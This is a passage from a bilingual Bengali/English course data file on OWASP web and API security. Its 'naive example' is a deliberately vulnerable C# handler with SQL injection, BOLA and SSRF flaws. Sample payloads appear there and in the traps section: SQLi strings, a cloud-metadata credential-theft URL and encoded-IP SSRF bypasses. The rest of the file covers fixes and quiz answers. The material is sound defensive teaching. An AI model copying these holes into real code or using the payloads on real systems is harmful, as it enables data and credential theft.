            bn: "লগইন করা ইউজার অন্য টেন্যান্টের ID বদলে ডেটা দেখা (OWASP API1)। সমাধান: প্রতিটি কোয়েরিতে `tenant_id` চেক ও ডাটাবেস Row-Level Security (RLS)।",
            en: "Broken Object Level Authorization: swapping an object ID to read another tenant's data. Defended via server-side `tenant_id` scoping and Postgres RLS.",
          },
        },
        {
          term: "SSRF (Server-Side Request Forgery)",
          meaning: {
            bn: "ব্যাকএন্ড সার্ভারকে দিয়ে অ্যাটাকার-নির্দেশিত URL ফেচ করিয়ে ক্লাউড মেটাডেটা (`169.254.169.254`) বা প্রাইভেট RFC1918 সার্ভিস চুরি করা।",
            en: "Tricking a server into making HTTP requests to internal targets like cloud IMDS (`169.254.169.254`), loopback, or RFC1918 subnets.",
          },
        },
        {
          term: "XSS Encoding, CSP & SameSite Cookies",
          meaning: {
            bn: "কনটেক্সট-সচেতন HTML এনকোডিং ও Content-Security-Policy (XSS রোধ) এবং `HttpOnly; Secure; SameSite=Strict/Lax` কুকি (CSRF রোধ)।",
            en: "Output encoding plus strict CSP headers stop XSS script execution; `HttpOnly; Secure; SameSite` cookies plus anti-CSRF tokens stop cross-site request forgery.",
          },
        },
        {
          term: "Argon2id Password Hashing",
          meaning: {
            bn: "মেমোরি-হার্ড ও সল্টেড পাসওয়ার্ড হ্যাশিং অ্যালগরিদম—দ্রুত SHA-256/MD5-এর মতো GPU দিয়ে সেকেন্ডে বিলিয়ন বার ক্র্যাক করা যায় না।",
            en: "Modern memory-hard, salted password KDF designed to resist GPU/ASIC brute-force cracking (unlike fast hashes like SHA-256 or MD5).",
          },
        },
      ],
    },

    naiveExample: {
      heading: {
        bn: "ট্রিপল ডিজাস্টার API: এক এন্ডপয়েন্টেই SQLi + BOLA + SSRF!",
        en: "Triple-Threat API: SQLi + BOLA/IDOR + SSRF in One Handler",
      },
      intro: {
        bn: "নিচের ছোট এন্ডপয়েন্টটি দেখতে সাধারণ মনে হলেও এতে তিনটি মারাত্মক OWASP বাগ লুকিয়ে আছে। দেখো একজন অ্যাটাকার কীভাবে এক মিনিটে পুরো ক্লাউড অ্যাকাউন্ট দখল করে!",
        en: "This innocent-looking invoice webhook handler packs three critical OWASP flaws into 10 lines. Watch how an attacker compromises both tenant data and cloud credentials.",
      },
      lang: "csharp",
      code: `// VULNERABLE: Raw SQL + No Tenant Check + Unvalidated Server-Side Fetch
app.MapPost("/api/invoices/{id}/notify", async (string id, string webhookUrl, AppDbContext db, HttpClient http) =>
{
    // 1. SQLi + 2. BOLA (no tenant_id check!)
    var inv = await db.Invoices
        .FromSqlRaw($"SELECT * FROM Invoices WHERE Id = '{id}'")
        .FirstOrDefaultAsync();

    // 3. SSRF: blindly fetches attacker-supplied URL!
    var response = await http.GetStringAsync(webhookUrl);
    return Results.Ok(new { inv, response });
});`,
      output: `[SQLi] id = "' OR '1'='1" -> returns first tenant's confidential invoice!
[BOLA] id = "9042"        -> Tenant A reads Tenant B's $480,000 invoice!
[SSRF] webhookUrl = "http://169.254.169.254/latest/meta-data/iam/security-credentials/prod"
       -> {"AccessKeyId":"ASIA...", "SecretAccessKey":"***STOLEN***"}`,
      whyItFailed: [
        {
          bn: "`FromSqlRaw` এর ভেতর C# string interpolation (`$`) বসানোয় ইউজার ইনপুট সরাসরি SQL সিনট্যাক্স বদলে দিয়েছে।",
          en: "String interpolation passed to `FromSqlRaw` merges untrusted input directly into the SQL command.",
        },
        {
          bn: "ভ্যালিড লগইন থাকলেও কোয়েরিতে `TenantId == callerTenantId` না থাকায় অন্য কোম্পানির ইনভয়েস পড়া গেছে (BOLA/IDOR)।",
          en: "Authenticating the user never checked whether the caller's tenant actually owns invoice `9042` (BOLA/IDOR).",
        },
        {
          bn: "`HttpClient` কোনো IP/ডোমেইন যাচাই ছাড়াই AWS/GCP ক্লাউড মেটাডেটা এন্ডপয়েন্ট `169.254.169.254` ফেচ করে IAM ক্রেডেনশিয়াল ফিরিয়ে দিয়েছে।",
          en: "Fetching an unvalidated URL let the attacker pivot into the cloud metadata service (`169.254.169.254`) and steal IAM keys.",
        },
      ],
    },

    microSteps: [
      {
        stepTitle: {
          bn: "ধাপ ১: Parameterized Query + BOLA/IDOR ও Postgres RLS",
          en: "Step 1: Kill SQLi & BOLA With Parameterized Queries + Postgres RLS",
        },
        explain: {
          bn: "প্যারামিটার বাইন্ডিং SQLi বন্ধ করে, আর `TenantId` ফিল্টার + Postgres Row-Level Security (RLS) নিশ্চিত করে যে কোডে ভুল হলেও ডাটাবেস নিজেই অন্য টেন্যান্টের রো লুকিয়ে রাখবে।",
          en: "Use parameterized LINQ/SQL to kill SQLi, and pair explicit `TenantId` predicates with Postgres RLS so the database itself enforces tenant isolation.",
        },
        lang: "csharp",
        code: `// Safe parameterized query + server-derived tenant_id from JWT
var tenantId = user.FindFirstValue("tenant_id")
    ?? throw new UnauthorizedAccessException();

await db.Database.ExecuteSqlInterpolatedAsync(
    $"SET LOCAL app.tenant_id = {tenantId}"); // Activates Postgres RLS policy!

var invoice = await db.Invoices
    .AsNoTracking()
    .FirstOrDefaultAsync(i => i.Id == invoiceId && i.TenantId == tenantId);`,
        output: `SQLi Blocked: bound as @p0 | BOLA Blocked: 0 rows returned for Tenant B's ID`,
        breakdown: [
          {
            bn: "Postgres-এ `CREATE POLICY tenant_iso ON invoices USING (tenant_id = current_setting('app.tenant_id'));` থাকলে কোনো ডেভেলপার `WHERE` ভুলে গেলেও ক্রস-টেন্যান্ট লিক হবে না।",
            en: "With Postgres RLS enabled, even a forgotten `WHERE` clause in application code cannot leak another tenant's rows.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ২: SSRF প্রতিরোধ—DNS রিজলভ করে Private/Metadata IP ব্লক",
          en: "Step 2: Block SSRF by Filtering Cloud Metadata & RFC1918 IPs After DNS Lookup",
        },
        explain: {
          bn: "শুধু স্ট্রিং চেক নয়—URL-এর স্কিম `https` হতে হবে, DNS রিজলভ করে প্রতিটি IP পরীক্ষা করতে হবে যেন তা `169.254.169.254`, `127.0.0.0/8`, বা RFC1918 (`10/8`, `172.16/12`, `192.168/16`) না হয়।",
          en: "Enforce HTTPS, resolve DNS, and reject loopback, link-local (`169.254.0.0/16`), and RFC1918 private addresses—and disable automatic HTTP redirects.",
        },
        lang: "csharp",
        code: `static bool IsBlockedIp(IPAddress ip)
{
    if (IPAddress.IsLoopback(ip)) return true;
    var b = ip.MapToIPv4().GetAddressBytes();
    return b[0] == 10                                  // 10.0.0.0/8 (RFC1918)
        || (b[0] == 172 && b[1] >= 16 && b[1] <= 31)   // 172.16.0.0/12
        || (b[0] == 192 && b[1] == 168)                // 192.168.0.0/16
        || (b[0] == 169 && b[1] == 254);               // 169.254.0.0/16 (Cloud IMDS)
}`,
        output: `SSRF Blocked: 169.254.169.254 matched link-local/IMDS deny range`,
        breakdown: [
          {
            bn: "রিডাইরেক্ট (`302 -> http://169.254.169.254`) এড়াতে `AllowAutoRedirect = false` রাখো এবং IPv6 (`::1`, `fc00::/7`, `fe80::/10`) ব্লক করো।",
            en: "Disable `AllowAutoRedirect` so an allowed domain cannot 302-redirect into `169.254.169.254`, and also block IPv6 local ranges.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৩: XSS এনকোডিং, CSP হেডার ও CSRF/SameSite কুকি",
          en: "Step 3: Defend Against XSS (Encoding + CSP) & CSRF (SameSite Cookies)",
        },
        explain: {
          bn: "ব্রাউজারে ইউজার ডেটা কখনো কাঁচা HTML হিসেবে বসাবে না; পাশাপাশি কঠোর CSP হেডার ও `HttpOnly; Secure; SameSite=Strict` কুকি সেশন হাইজ্যাক ও CSRF আটকায়।",
          en: "Encode untrusted output, ship a strict Content-Security-Policy to block injected scripts, and lock session cookies with `HttpOnly`, `Secure`, and `SameSite`.",
        },
        lang: "csharp",
        code: `// Hardened response headers + CSRF-resistant session cookie
ctx.Response.Headers["Content-Security-Policy"] =
    "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'";

ctx.Response.Cookies.Append("session_id", token, new CookieOptions
{
    HttpOnly = true,              // JS document.cookie cannot read it
    Secure = true,                // HTTPS only
    SameSite = SameSiteMode.Strict // blocks cross-site CSRF requests
});`,
        output: `Blocked: inline <script> refused by CSP; cross-origin POST omitted SameSite cookie`,
        breakdown: [
          {
            bn: "`HttpOnly` থাকলেও XSS স্ক্রিপ্ট API কল করতে পারে—তাই Output Encoding + CSP ও SameSite একসাথে Defense-in-Depth তৈরি করে।",
            en: "`HttpOnly` stops cookie theft, CSP blocks inline scripts, and `SameSite=Strict` + anti-forgery tokens stop CSRF.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৪: Argon2id দিয়ে মেমোরি-হার্ড পাসওয়ার্ড হ্যাশিং",
          en: "Step 4: Hash Passwords With Memory-Hard Argon2id",
        },
        explain: {
          bn: "SHA-256 হ্যাশ বানানো হয়েছে গতির জন্য—তাই ডাটাবেস লিক হলে GPU দিয়ে সেকেন্ডে বিলিয়ন পাসওয়ার্ড ক্র্যাক হয়। পাসওয়ার্ডের জন্য সবসময় সল্টেড `Argon2id` ব্যবহার করো।",
          en: "Fast hashes like SHA-256 let GPUs crack leaked databases at billions of guesses/sec. Always hash passwords with salted, memory-hard `Argon2id`.",
        },
        lang: "rust",
        code: `use argon2::{Argon2, PasswordHasher, PasswordVerifier, password_hash::SaltString};

fn hash_password(plain: &[u8], salt: &SaltString) -> String {
    // OWASP baseline: Argon2id with unique random salt per user
    Argon2::default()
        .hash_password(plain, salt)
        .expect("argon2id hashing failed")
        .to_string() // PHC string stores algorithm, params, salt & hash
}`,
        output: `$argon2id$v=19$m=19456,t=2,p=1$R2F0Z...$9kL2xP...`,
        breakdown: [
          {
            bn: "প্রতিটি ইউজারের জন্য আলাদা ক্রিপ্টোগ্রাফিক সল্ট থাকায় একই পাসওয়ার্ডের দুজন ইউজারের হ্যাশ সম্পূর্ণ ভিন্ন হয় (Rainbow Table অকার্যকর)।",
            en: "A unique per-user random salt ensures identical passwords produce different hashes and defeats precomputed rainbow tables.",
          },
        ],
      },
    ],

    symbolWarning: {
      title: {
        bn: "Web & API সিকিউরিটির ৪টি সতর্কবার্তা সিম্বল",
        en: "4 High-Risk Web & API Security Symbols",
      },
      items: [
        {
          symbol: "169.254.169.254",
          context: { bn: "ক্লাউড মেটাডেটা এন্ডপয়েন্ট (IMDS)", en: "Cloud IMDS Target" },
          meaning: {
            bn: "AWS/GCP/Azure ইনস্ট্যান্সের ইন্টারনাল মেটাডেটা IP—SSRF পেলে অ্যাটাকার সবার আগে এখানে হামলা করে IAM টোকেন চুরি করে।",
            en: "Link-local cloud metadata service—the #1 target for SSRF attacks seeking IAM credentials. Always block & require IMDSv2.",
          },
        },
        {
          symbol: "FromSqlRaw($\"...\")",
          context: { bn: "EF Core কাঁচা SQL ফাঁদ", en: "EF Core SQLi Sink" },
          meaning: {
            bn: "`FromSqlRaw`-এ ইন্টারপোলেটেড স্ট্রিং দিলে প্যারামিটার তৈরি হয় না—সরাসরি SQL Injection তৈরি হয়! `FromSqlInterpolated` বা LINQ ব্যবহার করো।",
            en: "Passing an interpolated C# string to `FromSqlRaw` creates instant SQLi—use LINQ or `FromSqlInterpolated` instead.",
          },
        },
        {
          symbol: "SameSite=Strict",
          context: { bn: "Set-Cookie নিরাপত্তা অ্যাট্রিবিউট", en: "CSRF Cookie Defense" },
          meaning: {
            bn: "অন্য ওয়েবসাইট থেকে আসা ক্রস-অরিজিন রিকোয়েস্টে ব্রাউজার সেশন কুকি পাঠানো বন্ধ করে, ফলে CSRF অ্যাটাক ব্যর্থ হয়।",
            en: "Instructs browsers not to attach the session cookie on cross-site requests, blocking classic CSRF exploits.",
          },
        },
        {
          symbol: "Argon2id",
          context: { bn: "পাসওয়ার্ড স্টোরেজ KDF", en: "Password Hashing Standard" },
          meaning: {
            bn: "OWASP-প্রস্তাবিত মেমোরি-হার্ড পাসওয়ার্ড হ্যাশার; MD5, SHA-1, বা সল্টছাড়া SHA-256 কখনো পাসওয়ার্ডে ব্যবহার করবে না।",
            en: "OWASP-recommended memory-hard KDF resisting GPU/ASIC cracking and side-channel attacks.",
          },
        },
      ],
    },

    expressionInspector: [
      {
        expr: "WHERE id = @id AND tenant_id = @tid",
        type: "SQLi + BOLA Guard",
        value: "Dual Protection",
        explanation: {
          bn: "একই সাথে প্যারামিটার বাইন্ডিং SQL Injection আটকায় এবং `tenant_id` শর্ত অন্য টেন্যান্টের ডেটা পড়া (BOLA) বন্ধ করে।",
          en: "Bound parameters stop SQLi while the server-derived `tenant_id` predicate stops BOLA/IDOR in one query.",
        },
      },
      {
        expr: "SET LOCAL app.tenant_id = $1",
        type: "Postgres RLS Context",
        value: "Transaction-Scoped",
        explanation: {
          bn: "কানেকশন পুলে ডেটা লিক এড়াতে `SET LOCAL` কেবল বর্তমান ট্রানজ্যাকশনের জন্য RLS টেন্যান্ট আইডি সেট করে।",
          en: "Transaction-scoped session variable powering Postgres Row-Level Security without leaking across pooled connections.",
        },
      },
      {
        expr: "Content-Security-Policy: default-src 'self'",
        type: "HTTP Security Header",
        value: "Mitigates XSS",
        explanation: {
          bn: "ইনজেক্টেড ইনলাইন স্ক্রিপ্ট বা অজানা ডোমেইনের JS লোড হওয়া ব্রাউজার লেভেলেই ব্লক করে।",
          en: "Browser-enforced allowlist preventing attacker-injected inline scripts or external payloads from executing.",
        },
      },
      {
        expr: "AllowAutoRedirect = false",
        type: "HttpClientHandler",
        value: "Stops SSRF Redirect",
        explanation: {
          bn: "বৈধ পাবলিক URL থেকে `302 Found -> http://169.254.169.254` রিডাইরেক্ট করে SSRF বাইপাস হওয়া আটকায়।",
          en: "Prevents an attacker server from passing URL validation and then redirecting the backend to an internal IP.",
        },
      },
    ],

    traps: [
      {
        title: {
          bn: "Trap 1: `FromSqlRaw` + String Interpolation (EF Core-এ SQL Injection)",
          en: "Trap 1: Passing an Interpolated String to EF Core `FromSqlRaw`",
        },
        severity: "security",
        lang: "csharp",
        incorrectCode: `// C# formats the string BEFORE EF Core sees it -> SQL Injection!
var rows = await db.Users
    .FromSqlRaw($"SELECT * FROM Users WHERE Email = '{email}'")
    .ToListAsync();`,
        errorOutput: `SQLi EXECUTED: email="' UNION SELECT id, password_hash FROM admins --"`,
        correctCode: `// LINQ or FromSqlInterpolated auto-generates SQL parameters (@p0)
var rows = await db.Users
    .FromSqlInterpolated($"SELECT * FROM Users WHERE Email = {email}")
    .ToListAsync();`,
        explanation: {
          bn: "`FromSqlRaw` সাধারণ `string` নেয়, তাই `$\"...\"` আগেই জোড়া লেগে যায়। `FromSqlInterpolated` `FormattableString` নিয়ে নিরাপদ `@p0` প্যারামিটার বানায়।",
          en: "`FromSqlRaw` accepts a plain `string` (already interpolated), whereas `FromSqlInterpolated` receives a `FormattableString` and binds `@p0` safely.",
        },
      },
      {
        title: {
          bn: "Trap 2: শুধু URL স্ট্রিং দেখে SSRF চেক করা (IP Encoding / DNS Rebinding বাইপাস)",
          en: "Trap 2: Checking SSRF by Substring Instead of Resolved IP Addresses",
        },
        severity: "security",
        lang: "rust",
        incorrectCode: `// Easily bypassed by http://2130706433/ or http://localtest.me/ (resolves to 127.0.0.1)!
fn is_safe_url(url: &str) -> bool {
    !url.contains("localhost") && !url.contains("127.0.0.1") && !url.contains("169.254")
}`,
        errorOutput: `SSRF BYPASSED: http://0xa9fea9fe/latest/meta-data/ resolved to 169.254.169.254!`,
        correctCode: `use std::net::{IpAddr, ToSocketAddrs};

fn is_public_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => !(v4.is_private() || v4.is_loopback() || v4.is_link_local() || v4.is_unspecified()),
        IpAddr::V6(v6) => !(v6.is_loopback() || v6.is_unspecified() || (v6.segments()[0] & 0xfe00) == 0xfc00),
    }
}`,
        explanation: {
          bn: "হেক্স/ডেসিমাল IP (`0xa9fea9fe`) বা অ্যাটাকারের DNS রেকর্ড স্ট্রিং চেক অনায়াসে এড়িয়ে যায়। সবসময় DNS রিজলভ করে প্রতিটি IP রেঞ্জ যাচাই ও কানেকশন পিন করো।",
          en: "Hex IPs, octal notation, and attacker-controlled DNS trivially bypass substring checks. Resolve DNS, validate every IP range, and pin the validated IP.",
        },
      },
      {
        title: {
          bn: "Trap 3: পাসওয়ার্ডে Plain SHA-256 ও `strcmp` দিয়ে হ্যাশ তুলনা",
          en: "Trap 3: Hashing Passwords With Fast SHA-256 & Non-Constant-Time `strcmp`",
        },
        severity: "security",
        lang: "c",
        incorrectCode: `// BAD: fast unsalted hash + early-exit strcmp timing leak!
int verify_login(const char *stored_sha256, const char *candidate_sha256) {
    return strcmp(stored_sha256, candidate_sha256) == 0;
}`,
        errorOutput: `CRACKED: GPU cracked 10B unsalted SHA-256 hashes/sec + timing leak on prefix!`,
        correctCode: `// Use Argon2id KDF and constant-time comparison for digests/HMACs
int ct_equal(const unsigned char *a, const unsigned char *b, size_t len) {
    unsigned char diff = 0;
    for (size_t i = 0; i < len; i++) diff |= (a[i] ^ b[i]);
    return diff == 0;
}`,
        explanation: {
          bn: "`strcmp` প্রথম অমিল বাইটেই বেরিয়ে আসে (timing side-channel), আর সল্টবিহীন SHA-256 কয়েক সেকেন্ডেই GPU-তে ভেঙে ফেলা যায়।",
          en: "`strcmp` leaks matching prefix lengths via timing, and unsalted SHA-256 is far too fast for passwords—always use Argon2id plus constant-time verification.",
        },
      },
    ],

    advancedDive: {
      heading: {
        bn: "প্রোডাকশন Defense-in-Depth: Postgres RLS ও DNS-Rebinding-মুক্ত SSRF",
        en: "Production Defense-in-Depth: Postgres RLS & DNS-Pinning SSRF Guards",
      },
      intro: {
        bn: "সিনিয়র AppSec ইঞ্জিনিয়াররা শুধু অ্যাপ কোডের ওপর ভরসা করেন না—ডাটাবেস ইঞ্জিন ও সকেট লেয়ারে দ্বিতীয় সুরক্ষা দেয়াল তৈরি করেন।",
        en: "Senior AppSec engineers never rely on a single check—they enforce tenant isolation in Postgres itself and pin verified IPs at the socket layer.",
      },
      blocks: [
        {
          title: {
            bn: "১. Postgres Row-Level Security (RLS) দিয়ে জিরো-BOLA গ্যারান্টি",
            en: "1. Database-Enforced Tenant Isolation via Postgres RLS",
          },
          body: {
            bn: "`FORCE ROW LEVEL SECURITY` চালু করলে টেবিলের প্রতিটি `SELECT`/`UPDATE`/`DELETE` স্বয়ংক্রিয়ভাবে `app.tenant_id` দিয়ে ফিল্টার হয়—অ্যাপ কোডের কোনো কুয়েরি ভুলে ফিল্টার বাদ দিলেও ডেটা লিক হবে না।",
            en: "Enabling `FORCE ROW LEVEL SECURITY` forces Postgres to append the tenant predicate automatically to every query, eliminating entire classes of BOLA bugs.",
          },
          lang: "csharp",
          code: `// Migration SQL applied once on PostgreSQL:
// ALTER TABLE invoices ENABLE ROW LEVEL SECURITY;
// ALTER TABLE invoices FORCE ROW LEVEL SECURITY;
// CREATE POLICY invoices_tenant_isolation ON invoices
//   USING (tenant_id = current_setting('app.tenant_id', true));`,
        },
        {
          title: {
            bn: "২. `SocketsHttpHandler.ConnectCallback` দিয়ে DNS Rebinding বন্ধ",
            en: "2. Stopping DNS Rebinding With `SocketsHttpHandler.ConnectCallback`",
          },
          body: {
            bn: "যদি তুমি DNS চেক করে পরে `HttpClient.GetAsync(url)` কল করো, তবে দুই কলের মাঝে অ্যাটাকার DNS রেকর্ড বদলে `169.254.169.254` বসাতে পারে (TOCTOU / DNS Rebinding)। `ConnectCallback`-এ যাচাইকৃত `IPAddress`-এ সরাসরি সকেট কানেক্ট করলে এই ফাঁক বন্ধ হয়।",
            en: "Validating DNS before `GetAsync` still leaves a TOCTOU DNS-rebinding window. Resolve DNS inside `SocketsHttpHandler.ConnectCallback`, verify the IP is public, and connect directly to that exact `IPAddress`.",
          },
        },
      ],
      checklist: [
        {
          bn: "সব SQL কোয়েরিতে Parameterized Query বা LINQ ব্যবহার করো—কোনো স্ট্রিং কনক্যাটেনেশন নয়।",
          en: "Use parameterized queries or LINQ everywhere—zero raw string concatenation in SQL.",
        },
        {
          bn: "প্রতিটি অবজেক্ট এন্ডপয়েন্টে সার্ভার JWT-এর `tenant_id`/`owner_id` চেক এবং সম্ভব হলে Postgres RLS চালু রাখো।",
          en: "Enforce server-side `tenant_id`/`owner_id` scoping on every resource endpoint and enable DB RLS.",
        },
        {
          bn: "সার্ভার-সাইড URL ফেচে HTTPS বাধ্যতামূলক করো, DNS-রিজলভড Private/IMDS IP ব্লক করো এবং auto-redirect বন্ধ রাখো।",
          en: "Lock down outbound fetches: require HTTPS, validate resolved IPs against RFC1918/IMDS, and disable redirects.",
        },
        {
          bn: "XSS-এর জন্য Output Encoding + CSP, CSRF-এর জন্য `SameSite` কুকি, এবং পাসওয়ার্ডে `Argon2id` ব্যবহার করো।",
          en: "Ship output encoding + strict CSP (XSS), `HttpOnly; Secure; SameSite` cookies (CSRF), and `Argon2id` password hashing.",
        },
      ],
    },

    practicePrompt: {
      title: {
        bn: "মিনি চ্যালেঞ্জ: SSRF-নিরাপদ Webhook URL ভ্যালিডেটর",
        en: "Mini Challenge: Build an SSRF-Safe Webhook URL Validator",
      },
      prompt: {
        bn: "একটি `ValidateWebhookUriAsync(string rawUrl)` ফাংশন লেখো যা শুধু `https://` অনুমোদন করবে, DNS রিজলভ করে `127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, ও `169.254.0.0/16` ব্লক করবে এবং নিরাপদ হলে প্রথম বৈধ `IPAddress` ফেরাবে।",
        en: "Write `ValidateWebhookUriAsync(string rawUrl)` that allows only `https://`, resolves DNS, rejects loopback/RFC1918/IMDS (`169.254.0.0/16`) addresses, and returns the first verified public `IPAddress`.",
      },
      hint: {
        bn: "`Uri.TryCreate` দিয়ে স্কিম যাচাই করো, তারপর `Dns.GetHostAddressesAsync(uri.DnsSafeHost)` চালিয়ে প্রতিটি IP-তে প্রাইভেট রেঞ্জ চেক করো।",
        en: "Parse with `Uri.TryCreate`, verify `UriSchemeHttps`, resolve via `Dns.GetHostAddressesAsync`, and fail if ANY returned IP is non-public.",
      },
      lang: "csharp",
      sampleSolution: `public static async Task<IPAddress> ValidateWebhookUriAsync(string rawUrl, CancellationToken ct)
{
    if (!Uri.TryCreate(rawUrl, UriKind.Absolute, out var uri) || uri.Scheme != Uri.UriSchemeHttps)
        throw new SecurityException("Only HTTPS webhook URLs are allowed.");

    var ips = await Dns.GetHostAddressesAsync(uri.DnsSafeHost, ct);
    if (ips.Length == 0)
        throw new SecurityException("DNS resolution returned no addresses.");

    foreach (var ip in ips)
    {
        if (IPAddress.IsLoopback(ip)) throw new SecurityException("Loopback blocked.");
        var b = ip.MapToIPv4().GetAddressBytes();
        bool blocked = b[0] == 10 || b[0] == 0
            || (b[0] == 172 && b[1] >= 16 && b[1] <= 31)
            || (b[0] == 192 && b[1] == 168)
            || (b[0] == 169 && b[1] == 254);
        if (blocked) throw new SecurityException($"Private/metadata IP blocked: {ip}");
    }
    return ips[0];
}`,
    },

    nextBridge: {
      text: {
        bn: "ক্লাসিক Web ও API সিকিউরিটি (SQLi, BOLA, SSRF, XSS, Argon2id) এখন তোমার আয়ত্তে। **কিন্তু যখন একই ইনজেকশন সমস্যা AI ও LLM অ্যাপে ঢুকে পড়ে, তখন কী ঘটে?** চলো দেখি OWASP LLM Top 10 চ্যাপ্টারে!",
        en: "You've mastered classic Web & API defenses against SQLi, BOLA, SSRF, XSS, and weak hashing. **Next: see how the exact same trust-boundary failures reappear in AI systems** in OWASP LLM Top 10.",
      },
      nextSlug: "owasp-llm-top10",
      nextTitle: {
        bn: "AI যুগের নিরাপত্তা: OWASP LLM Top 10",
        en: "AI-Era Security: OWASP LLM Top 10",
      },
    },

    extraTradeoffs: [
      {
        label: { bn: "SQL Injection প্রতিরোধ", en: "SQL Injection Defense" },
        c: { bn: "ম্যানুয়াল `sqlite3_bind_*` / `PQexecParams`", en: "Manual `sqlite3_bind_*` / `PQexecParams`" },
        rust: { bn: "`sqlx::query!` কম্পাইল-টাইম প্যারামিটার চেক", en: "`sqlx::query!` compile-time verified params" },
        csharp: { bn: "EF Core LINQ ও `FromSqlInterpolated`", en: "EF Core LINQ & `FromSqlInterpolated`" },
      },
      {
        label: { bn: "পাসওয়ার্ড KDF ও ক্রিপ্টো", en: "Password KDF & Crypto" },
        c: { bn: "`libsodium` / `libargon2` + ম্যানুয়াল মেমোরি জিরোইং", en: "`libsodium`/`libargon2` + manual zeroing" },
        rust: { bn: "`argon2` crate + `zeroize` মেমোরি সেফটি", en: "`argon2` crate + `zeroize` memory safety" },
        csharp: { bn: "Argon2id প্যাকেজ অথবা ASP.NET Identity PBKDF2-SHA512", en: "Argon2id packages / ASP.NET Identity KDF" },
      },
      {
        label: { bn: "SSRF সকেট হার্ডেনিং", en: "SSRF Socket Hardening" },
        c: { bn: "কানেক্টের আগে `getaddrinfo` আইপি ফিল্টার", en: "Pre-connect `getaddrinfo` IP filter" },
        rust: { bn: "`reqwest` কাস্টম DNS resolver + IP পিনিং", en: "`reqwest` custom DNS resolver + IP pinning" },
        csharp: { bn: "`SocketsHttpHandler.ConnectCallback` পিনিং", en: "`SocketsHttpHandler.ConnectCallback` pinning" },
      },
    ],

    extraQuiz: [
      {
        id: "owasp-q2",
        question: {
          bn: "মাল্টি-টেন্যান্ট SaaS অ্যাপে BOLA/IDOR ঠেকাতে অ্যাপ্লিকেশন `tenant_id` ফিল্টারের পাশাপাশি ডাটাবেস লেয়ারে কোন ফিচারটি দ্বিতীয় প্রতিরক্ষা স্তর দেয়?",
          en: "In a multi-tenant SaaS app, which database feature provides a second defense-in-depth layer against BOLA/IDOR even if code misses a `WHERE` clause?",
        },
        options: [
          { bn: "PostgreSQL Row-Level Security (RLS) পলিসি", en: "PostgreSQL Row-Level Security (RLS) policies" },
          { bn: "টেবিলের নাম বড় হাতের অক্ষরে লেখা", en: "Uppercasing SQL table names" },
          { bn: "CORS `*` চালু করা", en: "Enabling wildcard CORS headers" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "Postgres RLS (`FORCE ROW LEVEL SECURITY`) প্রতিটি কোয়েরিতে স্বয়ংক্রিয়ভাবে `tenant_id` শর্ত প্রয়োগ করে, ফলে কোড ভুল হলেও ক্রস-টেন্যান্ট ডেটা লিক হয় না।",
          en: "Postgres RLS enforces tenant scoping inside the database engine itself, blocking cross-tenant reads even if an endpoint omits a filter.",
        },
      },
      {
        id: "owasp-q3",
        question: {
          bn: "একটি ওয়েবহুক ফিচারে SSRF ঠেকাতে শুধু `!url.Contains(\"169.254.169.254\")` চেক করা কেন যথেষ্ট নয়?",
          en: "Why is checking `!url.Contains(\"169.254.169.254\")` NOT enough to stop SSRF in a webhook feature?",
        },
        options: [
          { bn: "অ্যাটাকার নিজস্ব ডোমেইন, হেক্স IP (`0xa9fea9fe`), বা `302` রিডাইরেক্ট দিয়ে সহজেই প্রাইভেট/মেটাডেটা IP-তে পৌঁছাতে পারে", en: "Attackers bypass string checks via custom DNS records, alternate IP encodings, or `302` redirects to internal IPs" },
          { bn: "C# স্ট্রিং চেক HTTPS-এ কাজ করে না", en: "String checks fail on HTTPS URLs" },
          { bn: "`169.254.169.254` একটি পাবলিক Google DNS IP", en: "`169.254.169.254` is a public Google DNS IP" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "নিরাপদ SSRF ডিফেন্সের জন্য DNS রিজলভ করে প্রতিটি IP রেঞ্জ (RFC1918, loopback, link-local) ব্লক, রিডাইরেক্ট বন্ধ এবং IP পিনিং করতে হয়।",
          en: "You must resolve DNS, block all private/loopback/link-local IP ranges, disable redirects, and pin the verified IP at socket connect time.",
        },
      },
      {
        id: "owasp-q4",
        question: {
          bn: "কোন কুকি অ্যাট্রিবিউটটি ক্রস-সাইট রিকোয়েস্টের সাথে ব্রাউজার কর্তৃক সেশন কুকি পাঠানো বন্ধ করে CSRF আক্রমণ আটকায়?",
          en: "Which cookie attribute mitigates CSRF by stopping browsers from attaching session cookies to cross-site requests?",
        },
        options: [
          { bn: "`SameSite=Strict` (বা `SameSite=Lax`)", en: "`SameSite=Strict` (or `SameSite=Lax`)" },
          { bn: "`Max-Age=999999`", en: "`Max-Age=999999`" },
          { bn: "`Path=/public`", en: "`Path=/public`" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "`SameSite` কুকি অ্যাট্রিবিউট ক্রস-অরিজিন ফর্ম সাবমিশনে সেশন কুকি পাঠানো সীমাবদ্ধ করে; সাথে `HttpOnly` ও `Secure` রাখা বাধ্যতামূলক।",
          en: "`SameSite=Strict`/`Lax` prevents cross-site requests from carrying your session cookie; combine with `HttpOnly`, `Secure`, and anti-CSRF tokens.",
        },
      },
      {
        id: "owasp-q5",
        question: {
          bn: "ইউজার পাসওয়ার্ড সংরক্ষণের জন্য সল্টবিহীন `SHA-256`-এর বদলে `Argon2id` কেন ব্যবহার করতে হয়?",
          en: "Why should passwords be hashed with `Argon2id` instead of plain `SHA-256`?",
        },
        options: [
          { bn: "`Argon2id` মেমোরি-হার্ড ও সল্টেড হওয়ায় GPU/ASIC দিয়ে দ্রুত ব্রুট-ফোর্স করা অত্যন্ত ব্যয়বহুল", en: "`Argon2id` is salted and memory-hard, making GPU/ASIC brute-force cracking orders of magnitude slower" },
          { bn: "`Argon2id` দিয়ে আসল পাসওয়ার্ড ডিক্রিপ্ট করে দেখা যায়", en: "`Argon2id` lets admins decrypt original passwords" },
          { bn: "`SHA-256` স্ট্রিং লম্বা হলে ক্র্যাশ করে", en: "`SHA-256` crashes on long strings" },
        ],
        correctIndex: 0,
        explanation: {
